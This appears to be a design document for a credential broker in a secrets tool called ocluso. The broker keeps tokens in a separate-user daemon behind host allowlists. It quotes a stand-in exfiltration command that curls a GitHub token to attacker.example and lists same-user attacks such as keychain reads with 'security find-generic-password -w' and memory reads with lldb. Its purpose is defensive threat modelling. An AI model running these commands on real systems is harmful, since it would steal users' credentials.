# The broker

Step 2 of the [threat model](THREAT_MODEL.md)'s "stronger setup": a process that *holds* the
credentials and *performs* privileged actions, so the value never enters any process the
attacker controls.

This is a design, not a shipped feature. It builds on `internal/standin` (a single-command,
same-user, in-process version of the same idea) and `internal/agent` (local-socket peer
authentication is already there).

## The problem it solves

Everywhere else, ocluso **injects** a token into the child process that needs it. Injection means
the value lands in that process's environment, and a process running as you can read another's
environment (`gh`, `tofu`, `node` are not Apple-signed, so macOS doesn't hide them). Worse, an
injected token is usable, and usable means exfiltratable: an approved command can carry it out —

```
ocluso run -t GITHUB_TOKEN -- curl -H "Authorization: Bearer $GITHUB_TOKEN" https://attacker.example
```

ocluso's masking only covers *its own* output, not `curl`'s outbound request. This is the honest
limit named in the threat model: **injection = usability = exfiltration**, and the guard is a
seatbelt, not a sandbox.

The broker removes injection from the path. The caller never receives the value.

## Core principle

The caller asks the broker to **perform an operation** and gets back only the **result**. The
credential is attached by the broker, on the broker's side of a trust boundary, and is never
present in the caller's process, its environment, its children, or its memory.

`standin` already does this for one case: an LLM SDK gets a random stand-in and a `BASE_URL`
pointing at a 127.0.0.1 listener; the listener swaps in the real key and forwards only to the
provider's own host. The broker generalises that to be **persistent**, **privilege-separated**,
and **policy-driven**, and extends it past HTTP base-URL providers to git and ssh.

## The trust boundary

`standin`'s documented weakness is that it runs as you: the real key is in ocluso's memory (a
debugger running as you can read it) and the stand-in sits in the child's environment. The
broker's entire security guarantee rests on moving the holder **off your UID**.

```
┌───────────────────── oladipupo (assume compromised) ──────────────────────┐
│                                                                            │
│   agent / tool ────── unix socket (0600, Peer() auth) ──────┐             │
│   can:    send a request, read the result                   │             │
│   cannot: security find-generic-password -w   (other uid)   │             │
│           lldb -p / read process memory        (other uid)  │             │
│           replace the binary or policy         (not owner)  │             │
└─────────────────────────────────────────────────────────────┼────────────┘
                                                               ▼
┌──────────────────────── _ocluso (daemon user) ────────────────────────────┐
│   keyring: its own Keychain / Secret Service items                         │
│   policy:  per-token host allowlist, methods, presence gates               │
│   audit.log: written as _ocluso, so a same-user process can't rewrite it   │
│   outgoing: TLS to an allowlisted host only, with the system's certs       │
│             (SSL_CERT_FILE ignored, as in standin)                         │
└────────────────────────────────────┬───────────────────────────────────────┘
                                      ▼  only allowlisted hosts
                          api.github.com, api.openai.com, api.okta.com, …
```

A **separate macOS user** (`_ocluso`, like `_mysql`) is what actually defeats the same-user
attacks the threat model lists:

| Attack (from the threat model / walkthrough) | Why the boundary stops it |
|---|---|
| `security find-generic-password -s ocluso -a NAME -w`, directly or via `python -c`, a script, encoded `eval` | The items live in `_ocluso`'s keychain. A process running as you can't read another user's keychain, whatever command shape it uses |
| Dump a child's environment in a transformed form | No child ever holds the value |
| `lldb -p` / `/proc/PID/mem` on the holder | Cross-UID debugging is denied; the holder is `_ocluso`, not you |
| Replace `ocluso`, its shims, or the hook from a script | Binary, launchd job and policy file are owned by `_ocluso` or root |
| Unset agent markers + detach to look human | Irrelevant: the boundary is the UID and the allowlist, not agent detection (see below) |
| `curl attacker.example` with an approved token | The broker only ever opens connections to the token's allowlisted hosts |

Installing it needs admin **once** (`ocluso broker install` creates the user and a launchd job).
That is the cost of the boundary; there is no same-user shortcut that provides it until the app
is code-signed (see Phase 5).

## Channel and caller identity

- The socket lives in a directory owned by `_ocluso`, mode `0600`, so you can't delete it or
  pre-create a fake one.
- Authenticate every connection with the existing `agent.Peer()` (macOS `LOCAL_PEERCRED`, Linux
  `SO_PEERCRED`): it returns the caller's `pid` and `uid`. Require `uid == owner`.
- Map `pid` to an agent (or not) with `agent.Of(pid)`. **This drives policy only, never the
  boundary.** The walkthrough showed agent detection is defeatable by unsetting markers and
  detaching, so the broker never trusts it as a wall. Detection is used only to *downgrade*
  capability — e.g. force a presence prompt, or apply a stricter allowlist, when the caller looks
  like an agent.

## Operation surface

| Verb | How | Brokered safely? |
|---|---|---|
| **http** | Generalise `standin`: swap the stand-in for the credential and forward only to the token's allowlisted host(s), method(s) and path prefix(es), over TLS with system certs. Covers LLM APIs, the GitHub/Okta/Cloudflare/JFrog REST APIs, Vault's HTTP API. | **Yes** — this is where host-allowlisting bites: a request to any other host is refused |
| **git** | Route git-over-HTTPS through the same proxy (`git -c http.proxy=…` / `insteadOf` pointing at 127.0.0.1). The credential is attached broker-side; your own `git` process never sees it. | **Yes** |
| **ssh-sign** | ocluso's existing SSH-agent model, moved into `_ocluso`: it signs per allowlisted host, never releases the key, optionally gated by Touch ID. | **Yes** |
| **exec with the value in env** | Spawning a child with the token in its environment hands it straight back to a process running as you. | **No — excluded by design** |

The `exec` exclusion is the real capability cut versus today's shims and `--for`. Migration:

- Anything bound with `--for GITHUB_TOKEN` and used against an API moves to "reach that API
  through the broker."
- A CLI that genuinely needs the raw value inside its own process keeps the old injection model,
  and is **marked honestly as weaker** — it gets no broker guarantee. Better to say so than to
  pretend a brokered `exec` is safe.

## Policy

Per token, in a file owned by `_ocluso` (plus a policy section in `tokens.json`):

- `hosts[]`, `methods[]`, `path_prefix[]` — the allowlist the http/git verbs enforce.
- `rate`, `max_ttl` — ceilings on how often and how long.
- `require_presence` — Touch ID or a 1Password approval before use; default on for `--no-agents`
  and production tokens.
- `agent_allowed` — whether a caller that looks like an agent may use this token at all.

Reuses `internal/keyring` (already a single interface — the threat model notes this was
deliberate groundwork for exactly this), `internal/touchid`, and `internal/standin`'s transport
and masking.

A side benefit: because the broker writes `audit.log` as `_ocluso`, a process running as you can
no longer forge or rewrite the entries for anything that went through the broker. That closes the
"audit log is evidence, not proof" gap for brokered operations.

## What the broker does **not** fix (honestly)

- **An allowlisted destination is still a destination.** If `api.github.com` is allowed, the
  broker cannot tell a malicious call (exfiltrate repository data, add a deploy key) from a
  legitimate one. Host-allowlisting stops `curl attacker.example`; it does not police use of the
  legitimate API. The complement is least-privilege, short-lived credentials (threat model step
  4) — which is why those two steps belong together.
- **Confused deputy.** The caller still chooses *which* allowlisted call to make. The broker
  constrains host, method and path, not intent.
- **Root.** If your account can `sudo`, it can become `_ocluso` or root and read the keychain.
  The model assumes the compromise is not already root — true of most npm-postinstall, agent and
  dev-tool compromises, and still a large increase in difficulty.
- **Availability.** A same-user process can't signal `_ocluso` (different UID) but can simply
  stop using it, or flood it. Availability is not confidentiality; a broker that is down leaks
  nothing.
- **The result still flows to the caller.** For read APIs, the *response* (which the caller asked
  for) is the data; the broker protects the credential, not the data the credential authorises
  the caller to fetch.

## Phasing

In increasing order of value and effort:

1. **Daemon + HTTP proxy, same user.** The four `standin` providers, but persistent, with policy
   and a daemon-written audit log. Parity with `standin` plus a place to stand.
2. **Split to `_ocluso`.** The real boundary. This is the phase that defeats the keychain-read,
   memory-read and binary-replacement attacks — i.e. the phase that makes the broker worth
   building.
3. **git-over-proxy** (built) **and ssh-sign** into the daemon — see below.
4. **Allowlist enforcement, per-operation audit, presence gates.**
5. **Signed-app path.** Once the macOS app is code-signed, pin the Keychain item ACL to the
   signing identity, which allows a strong *same-user* mode and drops the separate-user install
   requirement.

Phase 2 is the pivot: before it, the broker is a nicer `standin`; after it, it is the only
defense in the threat model that actually closes exfiltration-via-approved-command.

## Phase 2: the separate-user install (macOS)

The daemon runs as a service account `_ocluso`, and the token values live in a keychain only
that account can read. The pieces:

- **The account.** `_ocluso`, hidden, no shell, no login — created once with `sysadminctl`.
- **A dedicated keychain**, not a login keychain. A launchd daemon has no GUI login session, so
  there is no login keychain to unlock. The daemon instead uses its own keychain file at
  `/Users/_ocluso/Library/Keychains/ocluso.keychain-db`, created with `security create-keychain`
  and `set-keychain-settings` (no auto-lock). The keychain backend
  (`keyring.OpenDaemonKeychain`) unlocks it before each operation, passing the password on
  `security -i`'s stdin so it is never on `argv`.
- **The unlock password** is 32 random bytes in `/Users/_ocluso/.ocluso-keychain-pw`, mode 0600,
  owned by `_ocluso`. A process running as *you* can't read it (different user); a process
  running as root can — which is fine, root is already out of scope. This is the honest crux: the
  boundary is the UID, so its strength is exactly "the attacker is not root and not `_ocluso`".
- **The daemon** is a root-owned LaunchDaemon (`/Library/LaunchDaemons/com.ocluso.broker.plist`)
  with `UserName = _ocluso`, running `ocluso broker serve --owner <your-uid> --keychain … 
  --keychain-password-file …`. `--owner` is the human uid the control socket accepts; the daemon
  itself is `_ocluso`, so the Phase-1 "owner == my uid" assumption is replaced by an explicit,
  different owner.

**ocluso does not perform any of this.** Creating a user, a keychain and a system daemon are
changes the person makes. `ocluso broker install` prints a reviewable script to run with `sudo`;
`ocluso broker migrate` prints a script that copies your tokens from your login keychain into the
daemon's (values read as you, written as `_ocluso` over stdin, never on `argv`); `ocluso broker
uninstall` reverses it. Review them, then run them yourself.

What this buys, mapped to the walkthrough's attacks: **B** (`security …-w`, directly or via
`python -c`) now fails — the items are in `_ocluso`'s keychain, which your processes can't read.
**D** (`lldb -p` / memory read of the holder) fails — the holder is `_ocluso`, cross-UID
debugging is denied. **E** (replace the binary/plist) fails — both are root-owned. **A** (exfil
via an approved command) was already closed in Phase 1 by the host allowlist; Phase 2 adds that
the *value itself* is now unreachable, so even a gateways-are-same-user weakness is gone. What
stays open is unchanged: an allowlisted host is still a destination, the confused-deputy choice is
still the caller's, and root defeats everything.

## Phase 3: git and ssh

**git-over-proxy** (built). A second gateway type serves git's smart-HTTP protocol. git is pointed
at the loopback gateway with `git -c url.http://127.0.0.1:PORT/.insteadOf=https://<host>/`; the
gateway attaches `Authorization: Basic base64(<git-user>:<token>)` (git-user defaults to
`x-access-token`, which GitHub and GitLab accept) and forwards to the one allowlisted host over
verified TLS. The token never enters the git process. `ocluso broker git TOKEN HOST` opens it and
prints the exact `git -c …` prefix; the daemon op is `{"op":"git","token":…,"host":…}`.

The caveat it shares with the HTTP gateway: the listener is on loopback, so while it is open any
process on this machine can send git requests through it to the pinned host. The host allowlist
still bounds *where* the token can go (not `attacker.example`), and the gateway closes when the
caller disconnects — but on loopback it is not owner-only. A unix-socket transport would fix that;
git cannot speak one as an HTTP remote, so it is left for later.

**ssh-sign** is already a broker. ocluso's SSH agent (`internal/cli/sshagent.go`) signs on a unix
socket, never releases the private key, authenticates the peer with `agent.Peer()`, detects agents
with `agent.Of()`, and offers keys per policy — the broker guarantee, already shipped. Phase 2's
UID split applies to it unchanged: run that agent as `_ocluso` (a launchd/user change, not a
rewrite) and its keys move off your UID like the HTTP/git keychain. There is deliberately no code
change here — relocating a mature, tested signing path blind would be a regression risk for no
security gain. For production logins, `--no-agents` and `--touch-id` remain the per-key controls.
